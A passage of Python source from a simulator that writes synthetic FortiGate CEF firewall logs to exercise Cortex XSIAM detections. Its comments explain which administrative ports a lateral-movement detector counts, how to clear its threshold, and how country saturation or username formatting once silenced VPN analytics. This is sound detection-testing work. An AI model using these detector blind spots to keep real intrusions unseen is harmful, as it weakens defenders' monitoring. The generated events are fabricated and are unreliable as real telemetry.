# pick its own: SSH was 15897 in some events and 15895 in others, SMB 16102/File.Sharing
# or 15445/Network.Service, LDAP 16072 or 15389, and SSL shared SSH's id 15897.
# _format_fortinet_cef normalises FTNTFGTappid/appcat to this table (risk stays
# per-event), and _app_for_destination reads it for non-web ports.
_CANON_APPS = {
    "SSH":      (15897, "Remote.Access",   "medium"),
    "RDP":      (16100, "Remote.Access",   "medium"),
    "SMB":      (16102, "File.Sharing",    "low"),
    "FTP":      (15896, "File.Sharing",    "low"),
    "SMTP":     (15900, "Email",           "low"),
    "LDAP":     (16072, "Network.Service", "low"),
    "NTP":      (16195, "Network.Service", "low"),
    "HTTP":     (15893, "Network.Service", "low"),
    "HTTPS":    (40568, "Network.Service", "low"),
    "SSL":      (15898, "Network.Service", "low"),
    # FortiGuard's real signature (fortiguard.com/appcontrol/15565): one name, not
    # Tor.Browser in traffic logs and Tor.Network in app-control logs.
    "Tor":      (15565, "Proxy",           "critical"),
}


def _app_for_destination(dhost, dpt):
    """(app, appid, category, risk) a FortiGate would report for this destination.

    The longest matching domain suffix wins, so a specific host (a tenant's
    examplecorp-my.sharepoint.com -> OneDrive) beats its parent domain
    (sharepoint.com -> SharePoint). Any other web session is generic HTTPS.BROWSER /
    HTTPS (443) or HTTP (80); other ports report their service."""
    host = str(dhost or "").lower().rstrip(".")
    if host:
        best = None
        for suffix, name in _APP_BY_DOMAIN.items():
            if host == suffix or host.endswith("." + suffix):
                if best is None or len(suffix) > len(best[0]):
                    best = (suffix, name)
        if best:
            return _BENIGN_APP_BY_NAME[best[1]]
    try:
        port = int(dpt)
    except (TypeError, ValueError):
        port = 443
    if port == 443:
        return _BENIGN_APP_BY_NAME["HTTPS.BROWSER" if random.random() < 0.7 else "HTTPS"]
    if port == 80:
        return _BENIGN_APP_BY_NAME["HTTP"]
    svc = _port_to_service(port)
    if svc in _CANON_APPS:
        return (svc,) + _CANON_APPS[svc]
    return (_port_to_service(port), 15000 + port % 1000, "Network.Service", "low")


# Ports XSIAM's NDR lateral-movement analytics treats as an "administrative
# action": remote shell, remote file transfer and remote console services.
# Mapped to (service, app, appid, appcat, apprisk) so every app field the CEF
# builder seeds with a random benign value is overwritten with the real service.
_ADMIN_SERVICE_PORTS = {
    22:  ("SSH",     "SSH",    15895, "Network.Service", "medium"),
    69:  ("TFTP",    "TFTP",   15069, "Network.Service", "medium"),
    512: ("EXEC",    "REXEC",  16221, "Remote.Access",   "high"),
    992: ("TELNETS", "Telnet", 15894, "Remote.Access",   "high"),
}

# Ports the analytics profile is confirmed to count toward the new-administrative-
# action total on this data source. Remote-shell sessions are ingested but not
# counted, so the burst is filled only from these: the countable session count then
# clears the detection threshold on every invocation rather than depending on how
# the random port mix happens to fall.
_ADMIN_PORT_FILL = (22, 69)

# Dedicated internal management segment for administrative-behaviour sessions.
# It sits inside config['internal_networks'] (172.18.0.0/16) so destinations are
# genuinely internal, but is disjoint from config['internal_servers'] — which are
# the only addresses any other generator reaches on an administrative port.
_ADMIN_SEGMENT_PREFIX = "172.18"
_ADMIN_SEGMENT_BASE3  = 128          # third octet 128-255, i.e. a /17
_ADMIN_SEGMENT_SPAN   = 128 * 256    # addresses available in the segment
_ADMIN_BLOCK_SIZE     = 16           # addresses reserved per invocation

# In-memory only, by design: single-session operation, no disk persistence.
_admin_block_cursor = None


def _next_admin_targets(count):
    """Reserve `count` internal destinations not yet used on an administrative port.

    The detector counts FIRST-SEEN (destination, administrative port) pairs per
    source host, so a generator that reuses destinations exhausts itself after one
    run. The cursor is seeded from the wall clock and only ever moves forward, so a
    process restart cannot rewind onto addresses an earlier run already spent.
    """
    global _admin_block_cursor
    hour_slot = int(time.time() // 3600)
    if _admin_block_cursor is None or _admin_block_cursor < hour_slot:
        _admin_block_cursor = hour_slot
    block = _admin_block_cursor
    _admin_block_cursor += 1

    targets = []
    for i in range(count):
        idx = (block * _ADMIN_BLOCK_SIZE + i) % _ADMIN_SEGMENT_SPAN
        targets.append("%s.%d.%d" % (_ADMIN_SEGMENT_PREFIX,
                                     _ADMIN_SEGMENT_BASE3 + (idx // 256), idx % 256))
    return targets


def _admin_port_sequence(count):
    """Port list of length `count` in which every administrative port appears.

    Only the fill ports are known to be counted as administrative actions by the
    analytics profile; sessions on the remaining ports are ingested but may be
    ignored. Every port still appears once so the traffic looks like a real
    maintenance sweep, but the countable sessions carry the detection on their own.
    """
    seq = list(_ADMIN_SERVICE_PORTS)
    while len(seq) < count:
        seq.append(random.choice(_ADMIN_PORT_FILL))
    random.shuffle(seq)
    return seq[:count]


# Helper functions

def _cef_escape(v):
    """Escapes a CEF extension value per ArcSight CEF spec.
    Backslash must be escaped first, then '=' and newlines."""
    s = str(v)
    s = s.replace("\\", "\\\\")
    s = s.replace("=",  "\\=")
    s = s.replace("\n", "\\n")
    s = s.replace("\r", "\\r")
    return s


def _get_threat_interval(threat_level, config):
    if threat_level == "Benign Traffic Only":
        return 86400 * 365
    return config.get("threat_generation_levels", {}).get(threat_level, 7200)


def _get_config(config):
    return config.get(CONFIG_KEY, {})


def _random_external_ip():
    """Public (non-RFC-1918) IP from the shared ambient external-traffic pool.

    DO NOT "FIX" THIS BACK to `random.choice(first_octets)` + 3 random octets.
    That construction picked a random host inside one of 14
    different /8 blocks; a /8 spans dozens of countries, and across all modules it
    was a primary driver of the 210 DISTINCT COUNTRIES seen in
    xdm.source.location.country over 30 days.  That saturation permanently
    silenced the XSIAM analytic "First successful VPN access from a country in
    organization", which only fires on a country unseen org-wide for 30 days.
    session_utils.random_external_ip() draws from 35 individually XSIAM-PROBED
    /24s that are disjoint from config['vpn_novel_country_pool'].
    """
    return random_external_ip()


def _live_tor_nodes(config):
    """Config's Tor list when the simulator populated it, else the live list."""
    try:
        from modules.tor_enrichment import live_tor_nodes
    except ImportError:  # pragma: no cover - script-style import
        from tor_enrichment import live_tor_nodes
    return live_tor_nodes(config)


def _dns_precursor(config, src_ip, user, shost, domain, answer_ip=None):
    """Generate a DNS lookup precursor event for conversation-complete sequences.

    The client asks ITS Infoblox grid member (resolver.dns_server_for) -- the
    member the Infoblox module logs the same query on -- and FTNTFGTipaddr is
    the address the connection that follows actually goes to (`answer_ip`), or
    the shared answer for the name. It used to be 8.8.8.8 answering a random
    address, so the precursor, the Infoblox answer and the session never agreed.
    """
    forti_conf = _get_config(config)
    resolved = answer_ip or resolver.answer_for(domain, config)
    grid_name, grid_ip = resolver.dns_server_for(config, src_ip)
    fields = {
        "src":              src_ip,
        "spt":              random.randint(49152, 65535),
        "shost":            shost,
        "suser":            user,
        "dst":              forti_conf.get("dns_server") or grid_ip,
        "dhost":            f"{grid_name}.{resolver.internal_domain(config)}",
        "dpt":              53,
        "proto":            "17",
        "act":              "passthrough",
        "app":              "DNS",
        "FTNTFGTeventtype": "dns-query",
        "FTNTFGTqname":     domain,
        "FTNTFGTqtype":     "A",
        "FTNTFGTqclass":    "IN",
        "FTNTFGTipaddr":    resolved,
        "FTNTFGTpolicyid":  forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
        "FTNTFGTduration":  0,
        "out":              random.randint(50, 100),
        "in":               random.randint(50, 200),
        "FTNTFGTsentpkt":   1,
        "FTNTFGTrcvdpkt":   1,
        "FTNTFGTsrccountry":"Reserved",
        "FTNTFGTdstcountry":"Reserved",
        "FTNTFGTosname":    random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac":    _random_mac(shost),
        "FTNTFGTservice":   "DNS",
        "FTNTFGTlogdesc":   "DNS response",
        "FTNTFGTsrcintfrole": "lan",
        "FTNTFGTdstintfrole": "dmz",
        "externalId":       _session_id(),
        "outcome":          "success",
        "msg":              f"DNS query for {domain}",
    }
    return _format_fortinet_cef(config, "1501054802", "dns", "dns-query", "information", fields)


def _random_mac(host=None):
    """The source host's MAC -- stable per host, and the same NIC the Infoblox
    DHCP log leases to (session_utils.host_mac). It used to be a random OUI and
    random octets on EVERY event, so FTNTFGTsrcmac never identified a device and
    never matched a DHCP lease. Hostless flows still get a random address."""
    if host:
        return host_mac(host)
    ouis = ["00:50:56", "00:0c:29", "f4:8e:38", "3c:d9:2b", "28:d2:44", "f0:18:98"]
    return f"{random.choice(ouis)}:{random.randint(0,255):02x}:{random.randint(0,255):02x}:{random.randint(0,255):02x}"


def _session_id():
    """Random 32-bit unsigned integer for externalId (FortiGate sessionid)."""
    return str(random.randint(1, 4294967295))


def _conn_timing(duration_s=None):
    """Returns (duration_s, _ignored). duration_s suitable for FTNTFGTduration.
    The second return value is unused; FTNTFGTeventtime is set in _format_fortinet_cef."""
    if duration_s is None:
        duration_s = random.randint(5, 300)
    return duration_s, None


def _ext_geo():
    """Random external location for geo-enriched fields on external traffic."""
    return random.choice(_EXT_LOCATIONS)


# Countries hosting the bulk of real Tor exit capacity, weighted roughly by share.
_TOR_EXIT_COUNTRIES = [
    ("Germany", 34), ("Netherlands", 16), ("United States", 14), ("France", 10),
    ("Romania", 7), ("Finland", 6), ("Sweden", 5), ("Switzerland", 4),
    ("Austria", 2), ("Luxembourg", 2),
]


def _tor_exit_country(tor_entry):
    """Country to report for a Tor exit node.

    Uses the country carried on the config entry when it is a real one; the live
    torproject.org bulk list has no geo data and stamps "Unknown", so fall back to
    a weighted pick from the countries that actually host exit capacity.  Never
    returns "Reserved" -- a Tor exit is a public routable address, and FortiGate
    reports "Reserved" only for RFC1918 and other reserved ranges.
    """
    if isinstance(tor_entry, dict):
        c = (tor_entry.get("country") or "").strip()
        if c and c.lower() not in ("unknown", "reserved", "na", "n/a"):
            return c
    names, weights = zip(*_TOR_EXIT_COUNTRIES)
    return random.choices(names, weights=weights)[0]


# Port → FortiGate service name mapping (real FortiGate service names)
_PORT_SERVICE_MAP = {
    21: "FTP", 22: "SSH", 23: "TELNET", 25: "SMTP", 53: "DNS", 88: "KERBEROS",
    80: "HTTP", 110: "POP3", 123: "NTP", 143: "IMAP", 161: "SNMP",
    389: "LDAP", 443: "HTTPS", 445: "SMB", 465: "SMTPS", 514: "SYSLOG",
    587: "SMTP", 636: "LDAPS", 993: "IMAPS", 995: "POP3S",
    1433: "MSSQL", 1812: "RADIUS", 3306: "MYSQL", 3389: "RDP",
    5060: "SIP", 5432: "PGSQL", 5900: "VNC", 8080: "HTTP", 8443: "HTTPS",
}


def _port_to_service(dpt):
    """Map a destination port to the FortiGate service name."""
    return _PORT_SERVICE_MAP.get(int(dpt), f"tcp/{dpt}")


def _get_user_and_host_info(config, ip_address=None, session_context=None):
    """Returns (username, hostname) from session_context or config fallback."""
    if session_context:
        if ip_address:
            result = find_user_by_ip(session_context, ip_address)
            if result and result[0]:
                return result
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        if user_info:
            return user_info["username"], user_info.get("hostname")
    forti_conf = _get_config(config)
    user_map_rev = {v: k for k, v in (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {})).items()}
    username = user_map_rev.get(ip_address)
    hostname = None
    if username:
        hostname = forti_conf.get("device_map", {}).get(username, {}).get("hostname")
    return username or "unknown", hostname


# FortiOS binds a severity level to each log ID.  Only IDs we are confident about
# are pinned here; UTM log IDs legitimately vary and are left to the caller.
#   0000000013 = LOG_ID_TRAFFIC_END_FORWARD  -> always "notice" (accept AND deny)
#   1501054802 = DNS query                   -> always "information"
_LOGID_CANONICAL_LEVEL = {
    "0000000013": "notice",
    "1501054802": "information",
    # SSL VPN, per the FortiOS 7.6.4 log message reference. Until 2026-09-30 successful
    # tunnels were sent as 39426 (which is the LOGIN FAILURE id) and failures as the
    # undocumented 39428 / the tunnel-up id 39424 -- inverted.
    "0101039424": "information",   # LOG_ID_EVENT_SSL_VPN_USER_TUNNEL_UP
    "0101039425": "information",   # LOG_ID_EVENT_SSL_VPN_USER_TUNNEL_DOWN
    "0101039426": "alert",         # LOG_ID_EVENT_SSL_VPN_USER_SSL_LOGIN_FAIL
}


def _format_fortinet_cef(config, logid, log_type, subtype, log_level, extensions_dict):
    """
    Formats a Fortinet FortiGate CEF syslog message.

    CEF header:  CEF:0|Fortinet|Fortigate|v{version}|{logid[-5:]}|{type}:{subtype} {action}|{severity}|
    Syslog wrap: <PRI>timestamp hostname  CEF:...
    """
    # In FortiOS the severity level is bound to the log ID by the log definition,
    # not chosen per event.  Pin the ones we emit so a threat generator cannot
    # silently raise a traffic log to "warning" -- a real FortiGate marks bad
    # traffic via the UTM / app-control log and crlevel/crscore, and leaves the
    # forward-traffic log at its canonical level.
    _canonical = _LOGID_CANONICAL_LEVEL.get(logid)
    if _canonical:
        log_level = _canonical

    forti_conf  = _get_config(config)
    serial      = forti_conf.get("serial_number", "FGVM08TM21000001")
    vdom        = forti_conf.get("vdom", "root")
    fw_hostname = forti_conf.get("hostname", "FG-FW-01")
    cef_sev     = _SEVERITY_MAP.get(log_level, "3")

    # CEF Name field: genuine FortiGate uses "{type}:{subtype} {eventtype} {action}"
    # (e.g. "utm:virus infected blocked", "traffic:forward accept").
    act_val = extensions_dict.get("act", "")
    et_val  = extensions_dict.get("FTNTFGTeventtype", "")
    cef_name = " ".join(p for p in (f"{log_type}:{subtype}", et_val, act_val) if p)

    # Signature ID is the last five digits of the log ID (Fortinet's CEF mapping:
    # 0000000013 -> 00013, 1501054802 -> 54802); the full ID travels in FTNTFGTlogid.
    # The tenant parser models both forms identically (A/B, 2026-09-29).
    cef_header = (
        f"CEF:0|Fortinet|Fortigate|v7.6.4|{logid[-5:]}"
        f"|{cef_name}|{cef_sev}|"
    )

    # Base extensions present on every log
    base = {
        "deviceExternalId": serial,
        "dvchost":          fw_hostname,
        "FTNTFGTlogid":     logid,
        "FTNTFGTlevel":     log_level,
        "FTNTFGTsubtype":   subtype,
        "FTNTFGTvd":        vdom,
        "FTNTFGTeventtime": int(time.time() * 1_000_000_000),
        "FTNTFGTtz":        "+0000",
        "cat":              f"{log_type}:{subtype}",
    }

    merged = {**base, **extensions_dict}

    # One id/category per protocol app, whichever generator emitted it. A category of
    # "unscanned" is the deliberate rare-AppID marker, so it is kept.
    _canon = _CANON_APPS.get(merged.get("FTNTFGTapp"))
    if _canon:
        merged["FTNTFGTappid"] = _canon[0]
        if merged.get("FTNTFGTappcat") != "unscanned":
            merged["FTNTFGTappcat"] = _canon[1]
    elif merged.get("FTNTFGTapp") and not merged.get("FTNTFGTappid"):
        # An app with no id of its own (TELNET, IRC, tcp/139...): stable simulated id,
        # derived the same way as the SaaS catalog, never a blank.
        import zlib
        merged["FTNTFGTappid"] = 10000 + zlib.crc32(str(merged["FTNTFGTapp"]).encode()) % 40000

    # AD domain-qualify bare usernames so XSIAM Identity can stitch
    # firewall users (EXAMPLECORP\user) with cloud/SaaS users (user@examplecorp.com).
    # Orchestrated events set _no_user_qualify to keep the EXACT box user (bare).
    #
    # EXCEPT VPN authentication (event:vpn). Identity Analytics reduces
    # EXAMPLECORP\jdoe to the DOMAIN, collapsing every VPN user into one identity
    # called "examplecorp" (proven by A/B on ASA 2026-07-28). Measured 2026-09-17: 100%
    # of FortiGate's 6,561 weekly VPN events carried the prefix and no FortiGate VPN
    # analytic had ever fired; ASA — bare usernames — is the only vendor whose VPN
    # analytics fire. VPN events are therefore forced bare, prefix stripped.
    if subtype == "vpn":
        merged.pop('_no_user_qualify', None)
        for _ufield in ("suser", "duser", "FTNTFGTxauthuser"):
            if merged.get(_ufield):
                merged[_ufield] = vpn_username(merged[_ufield])
    elif not merged.pop('_no_user_qualify', False):
        for _ufield in ("suser", "duser", "FTNTFGTxauthuser"):
            _uval = merged.get(_ufield)
            if _uval and "\\" not in _uval and "@" not in _uval:
                merged[_ufield] = f"{ORG_UPPER}\\{_uval}"

    ext_string = " ".join(
        f"{k}={_cef_escape(v)}" for k, v in merged.items() if v is not None
    )

    # UTC, to agree with the hardcoded FTNTFGTtz=+0000 and the UTC-epoch
    # FTNTFGTeventtime below.  time.strftime() without a time tuple uses machine
    # LOCAL time, which put the header hours away from the eventtime it claims.
    _evt_ns = merged.get("FTNTFGTeventtime")
    try:
        _evt_epoch = int(_evt_ns) / 1_000_000_000 if _evt_ns else time.time()
    except (TypeError, ValueError):
        _evt_epoch = time.time()
    syslog_ts = time.strftime("%b %d %H:%M:%S", time.gmtime(_evt_epoch))
    return f"<{_SYSLOG_PRI}>{syslog_ts} {fw_hostname} {cef_header}{ext_string}"


def _base_traffic_fields(config, src_ip, shost, user, dst_ip, dhost, proto, dpt,
                          act, duration_s=None, src_country="Reserved",
                          dst_country=None, dst_city=None, dst_region=None,
                          src_os=None):
    """
    Returns the common extension dict used by all traffic and UTM events.
    Covers every XDM-mapped traffic field plus hunt-relevant extras.
    """
    forti_conf    = _get_config(config)
    lan_iface     = forti_conf.get("interface_lan", "port10")
    wan_iface     = forti_conf.get("interface_wan", "port1")
    policy_id     = forti_conf.get("default_policy_id", "1")
    policy_name   = forti_conf.get("default_policy_name", "allow-outbound")
    applist       = forti_conf.get("applist", "g-default")
    profile       = forti_conf.get("utm_profile", "default")
    duration_s, _ = _conn_timing(duration_s)
    sent_bytes    = random.randint(500, 20000)
    rcvd_bytes    = random.randint(10000, 300000)
    src_mac       = _random_mac(shost)
    os_name       = src_os or random.choice(_SRC_OS_WINDOWS)
    app_entry     = _app_for_destination(dhost, dpt)

    return {
        "src":                      src_ip,
        "spt":                      random.randint(49152, 65535),
        "shost":                    shost,
        "suser":                    user,
        "dst":                      dst_ip,
        "dpt":                      dpt,
        # dhost is a HOSTNAME field. Emit it only when a real name is known —
        # do NOT fall back to the destination IP. Genuine FortiGate omits dhost
        # for traffic with no resolved name; echoing the IP made XSIAM believe
        # hosts literally named "10.0.10.50" exist. Measured:
        # 86% of xdm.target.host.hostname values (2,996/3,458) were IP strings.
        # The CEF builder drops None, so this cleanly omits the field.
        "dhost":                    dhost,
        "proto":                    str(proto),
        "act":                      act,
        "out":                      sent_bytes,
        "in":                       rcvd_bytes,
        "FTNTFGTsentpkt":           random.randint(5, 100),
        "FTNTFGTrcvdpkt":           random.randint(20, 500),
        "FTNTFGTduration":          duration_s,
        "deviceInboundInterface":   lan_iface,
        "deviceOutboundInterface":  wan_iface,
        "FTNTFGTpolicyid":          policy_id,
        "FTNTFGTpolicyname":        policy_name,
        "FTNTFGTpolicytype":        "policy",
        "FTNTFGTpoluuid":           str(uuid.uuid4()),
        "FTNTFGTprofile":           profile,
        "FTNTFGTapplist":           applist,
        "FTNTFGTapp":               app_entry[0],
        "FTNTFGTappid":             app_entry[1],
        "FTNTFGTappcat":            app_entry[2],
        "FTNTFGTapprisk":           app_entry[3],
        "FTNTFGTgroup":             "Domain_Users",
        "FTNTFGTsrccountry":        src_country,
        "FTNTFGTdstcountry":        dst_country or "United States",
        "FTNTFGTdstcity":           dst_city,
        "FTNTFGTdstregion":         dst_region,
        "FTNTFGTosname":            os_name,
        "FTNTFGTsrcmac":            src_mac,
        "FTNTFGTmastersrcmac":      src_mac,
        "FTNTFGTsrcintfrole":       "lan",
        "FTNTFGTdstintfrole":       "wan",
        "FTNTFGTservice":           _port_to_service(dpt),
        "FTNTFGTlogdesc":           "Forward traffic" if act != "deny" else "Forward traffic denied",
        "externalId":               _session_id(),
        "outcome":                  "success" if act in ("accept", "allow", "passthrough") else "failed",
        "msg":                      f"Traffic {act} by policy {policy_name}",
    }


# Benign event generators

def _is_web_destination(dest):
    """True when the destination is a site you browse (443/80), not a DNS/NTP/SSH host."""
    ports = dest.get("ports")
    if ports:
        return bool(set(ports) & {443, 80})
    return "Web Browsing" in (dest.get("service_types") or ["Web Browsing"])


def _benign_destination(config, user, weighted=True, web_only=False):
    """(domain, ip) for a benign destination, where the ip is what that NAME resolves to.

    Before 2026-09-18 the name and the address were chosen from two unrelated
    pools -- `dst_ip` from the destination's CIDR, `domain` from config
    `benign_domains` -- so the pairing was meaningless, and no DNS answer from
    Infoblox matched a FortiGate destination.

    Both now come from modules/resolver.py, the same table Infoblox answers from,
    so a DNS response and the connection that follows carry the same address.
    """
    destinations = config.get("benign_egress_destinations") or [{}]
    if web_only:
        destinations = [d for d in destinations if _is_web_destination(d)] or destinations
    dest = (weighted_destination(user, destinations) if weighted
            else random.choice(destinations))
    domain = dest.get("domain") or dest.get("name", "example.com").lower().replace(" ", "")
    ip = resolver.resolve_one(domain)
    if not ip:
        # Resolver unavailable (soft-fail) -- keep the old behaviour so events
        # are still well-formed; only the DNS/firewall join is lost.
        try:
            ip = rand_ip_from_network(ip_network(dest.get("ip_range", "40.96.0.0/13"), strict=False))
        except Exception:
            ip = "40.96.0.1"
    return dest, domain, ip


def _generate_traffic_forward(config, src_ip, user, shost):
    """Normal outbound web browsing — traffic:forward allow."""
    dest, domain, dst_ip = _benign_destination(config, user)
    geo          = _ext_geo()
    duration_s   = random.randint(10, 600)

    # A public resolver (dns.google) is reached over DoH/443 -- clients here resolve
    # through the internal Infoblox grid, never straight to 8.8.8.8:53.
    if not _is_web_destination(dest) and (dest.get("ports") or [0])[0] != 53:
        # NTP / SSH host from the shared egress list: report its real service
        # and port, not a fabricated HTTPS session with a URL.
        dpt = 123 if "ntp" in domain.lower() else int((dest.get("ports") or [443])[0])
        fields = _base_traffic_fields(
            config, src_ip, shost, user, dst_ip, domain,
            "17" if dpt in (53, 123) else "6", dpt, "accept",
            duration_s=min(duration_s, 120), dst_country=dest.get("country", geo["country"])
        )
        fields.update({"app": _port_to_service(dpt), "msg": f"{_port_to_service(dpt)} session to {domain}"})
        return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, domain, "6", 443, "accept",
        duration_s=duration_s, dst_country=dest.get("country", geo["country"])
    )
    fields.update({
        "app":              "HTTPS",
        "request":          f"/{domain}/",
        "FTNTFGThttpmethod":"GET",
        "FTNTFGThttpcode":  random.choice(["200", "200", "200", "301", "304"]),
        "FTNTFGTreferralurl": f"https://{domain}/",
        "requestClientApplication": random.choice(_BROWSER_UA),
        "FTNTFGTcipher":    random.choice(_TLS_CIPHERS),
        "FTNTFGTtlsver":    random.choice(_TLS_VERSIONS),
        "FTNTFGTscertcname": f"*.{domain}",
        "FTNTFGTscertissuer": random.choice(_TLS_ISSUERS),
        "FTNTFGTdstcity":   geo["city"],
        "FTNTFGTdstregion": geo["region"],
        "msg":              f"HTTPS session to {domain}",
    })
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_inbound_block(config):
    """External probe denied at perimeter — traffic:forward deny."""
    forti_conf   = _get_config(config)
    ext_ip       = _random_external_ip()
    geo          = _ext_geo()
    target_ip    = random.choice(config.get("internal_servers", ["10.0.10.50"]))
    scan_port    = random.choice([22, 23, 80, 443, 445, 1433, 3306, 3389, 8080, 8443])
    wan_iface    = forti_conf.get("interface_wan", "port1")
    lan_iface    = forti_conf.get("interface_lan", "port10")

    fields = {
        "src":                      ext_ip,
        "spt":                      random.randint(1024, 65535),
        "dst":                      target_ip,
        "dpt":                      scan_port,
        "proto":                    "6",
        "act":                      "deny",
        "deviceInboundInterface":   wan_iface,
        "deviceOutboundInterface":  lan_iface,
        "FTNTFGTpolicyid":          "0",
        "FTNTFGTpolicyname":        "implicit-deny",
        "FTNTFGTpolicytype":        "policy",
        "FTNTFGTsrccountry":        geo["country"],
        "FTNTFGTsrccity":           geo["city"],
        "FTNTFGTsrcregion":         geo["region"],
        "FTNTFGTdstcountry":        "Reserved",
        "FTNTFGTduration":          0,
        "FTNTFGTservice":           _port_to_service(scan_port),
        "FTNTFGTlogdesc":           "Forward traffic denied",
        "FTNTFGTsrcintfrole":       "wan",
        "FTNTFGTdstintfrole":       "lan",
        "out":                      0,
        "in":                       0,
        "FTNTFGTsentpkt":           1,
        "FTNTFGTrcvdpkt":           0,
        "externalId":               _session_id(),
        "outcome":                  "failed",
        "reason":                   "no-policy-match",
        "msg":                      f"Denied by implicit policy from {geo['country']}",
    }
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_webfilter_allow(config, src_ip, user, shost):
    """Outbound web request inspected and allowed — utm:webfilter ftgd_allow."""
    dest, domain, dst_ip = _benign_destination(config, user, weighted=False, web_only=True)
    geo          = _ext_geo()

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, domain, "6", 443, "accept",
        dst_country=dest.get("country", geo["country"])
    )
    cat_id, cat_name = _webcat_for(domain, fields.get("FTNTFGTapp"), fields.get("FTNTFGTappcat"))
    fields.update({
        "app":              "HTTPS",
        "request":          f"https://{domain}/",
        "hostname":         domain,
        "FTNTFGTeventtype": "ftgd_allow",
        "cat":              str(cat_id),
        "FTNTFGTcatdesc":   cat_name,
        "requestContext":   cat_name,
        "FTNTFGThttpmethod":"GET",
        "FTNTFGThttpcode":  "200",
        "requestClientApplication": random.choice(_BROWSER_UA),
        "FTNTFGTprofile":   _get_config(config).get("webfilter_profile", "default-webfilter"),
        "msg":              f"URL allowed by webfilter: {domain}",
        "outcome":          "success",
    })
    return _format_fortinet_cef(config, "0201009218", "utm", "webfilter", "notice", fields)


def _generate_dns_query(config, src_ip, user, shost):
    """Outbound DNS query — utm:dns dns-query."""
    # `resolver_ip` -- NOT `resolver`, which would shadow the resolver module.
    _dest, domain, resolved = _benign_destination(config, user, weighted=False)
    qtype     = random.choices(["A", "AAAA", "MX", "TXT"], weights=[70, 15, 10, 5])[0]
    # Clients resolve through their Infoblox grid member (inside -> dmz). The
    # grid's own recursion (member -> forwarder) is the only DNS that reaches
    # the WAN, and it carries no user.
    grid_name, grid_ip = resolver.dns_server_for(config, src_ip)
    grid_fqdn = f"{grid_name}.{resolver.internal_domain(config)}"
    if random.random() < 0.4:
        src_ip, user, shost = grid_ip, None, grid_fqdn
        resolver_ip, dst_name, dst_role, dst_country = (
            random.choice(resolver.dns_forwarders(config)), None, "wan", "United States")
        dst_name = "dns.google" if resolver_ip.startswith("8.8.") else None
        src_role = "dmz"
    else:
        resolver_ip, dst_name, dst_role, dst_country, src_role = grid_ip, grid_fqdn, "dmz", "Reserved", "lan"

    fields = {
        "src":              src_ip,
        "spt":              random.randint(49152, 65535),
        "shost":            shost,
        "suser":            user,
        "dst":              resolver_ip,
        "dpt":              53,
        "dhost":            dst_name,
        "proto":            "17",
        "act":              "passthrough",
        "app":              "DNS",
        "FTNTFGTeventtype": "dns-query",
        "FTNTFGTqname":     domain,
        "FTNTFGTqtype":     qtype,
        "FTNTFGTqclass":    "IN",
        "FTNTFGTipaddr":    resolved,
        "FTNTFGTpolicyid":  "1",
        "FTNTFGTpolicyname": _get_config(config).get("default_policy_name", "allow-outbound"),
        "FTNTFGTprofile":   _get_config(config).get("dns_filter_profile", "default-dns-filter"),
        "FTNTFGTduration":  0,
        "out":              random.randint(50, 100),
        "in":               random.randint(50, 200),
        "FTNTFGTsentpkt":   1,
        "FTNTFGTrcvdpkt":   1,
        "FTNTFGTsrccountry":"Reserved",
        "FTNTFGTdstcountry":dst_country,
        "FTNTFGTosname":    random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac":    _random_mac(shost),
        "FTNTFGTservice":   "DNS",
        "FTNTFGTlogdesc":   "DNS response",
        "FTNTFGTsrcintfrole": src_role,
        "FTNTFGTdstintfrole": dst_role,
        "externalId":       _session_id(),
        "outcome":          "success",
        "msg":              f"DNS query for {domain} type {qtype}",
    }
    return _format_fortinet_cef(config, "1501054802", "dns", "dns-query", "information", fields)


def _generate_admin_event(config):
    """Admin login success or failure — event:system."""
    forti_conf   = _get_config(config)
    admin_users  = forti_conf.get("admin_users", ["admin"])
    # The shared operations team (mgmt_plane) mostly; the device's local accounts
    # occasionally. Admin logins come from the admin subnet only: until 2026-10-19 they
    # came from any user workstation, which made "admin from an unexpected source" the
    # baseline.
    user         = (mgmt_plane.admin_user(config) if random.random() < 0.85
                    else random.choice(admin_users))
    mgmt_ip      = forti_conf.get("management_ip", "10.0.30.14")
    src_ip       = mgmt_plane.admin_source(config)
    is_success   = random.random() > 0.15

    if is_success:
        fields = {
            "FTNTFGTlogdesc":  "Admin login successful",
            "duser":           user,
            "src":             src_ip,
            "dst":             mgmt_ip,
            "act":             "login",
            "outcome":         "success",
            "FTNTFGTmethod":   "https",
            "FTNTFGTduration": 0,
            "sproc":           f"https({src_ip})",
            "msg":             f"Administrator {user} login successful from https({src_ip})",
        }
        return _format_fortinet_cef(config, "0100032001", "event", "system", "notice", fields)
    else:
        fields = {
            "FTNTFGTlogdesc":  "Admin login failed",
            "duser":           user,
            "src":             src_ip,
            "dst":             mgmt_ip,
            "act":             "login",
            "outcome":         "failed",
            "reason":          "name_invalid",
            "FTNTFGTmethod":   "https",
            "FTNTFGTduration": 0,
            "sproc":           f"https({src_ip})",
            "msg":             f"Administrator {user} login failed from https({src_ip}) because of invalid user name",
        }
        return _format_fortinet_cef(config, "0100032002", "event", "system", "alert", fields)


def _generate_vpn_event(config, session_context=None):
    """SSL VPN tunnel up/down — event:vpn."""
    forti_conf   = _get_config(config)
    geo           = _ext_geo()
    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        user = user_info["username"] if user_info else random.choice(["jsmith", "bjones", "mwilliams"])
    else:
        umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
        user = random.choice(list(umap.keys())) if umap else random.choice(["jsmith", "bjones", "mwilliams", "rthomas"])
    ext_ip        = stable_vpn_ip(user)

    tunnel_ip     = f"10.212.134.{hash(user) % 100 + 100}"
    tunnel_id     = random.randint(100000, 999999)
    gw_ip         = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    is_up         = random.random() > 0.1

    fields = {
        "src":                  ext_ip,
        "dst":                  gw_ip,
        "dpt":                  443,
        "proto":                "6",
        "suser":                user,
        "FTNTFGTxauthuser":     user,
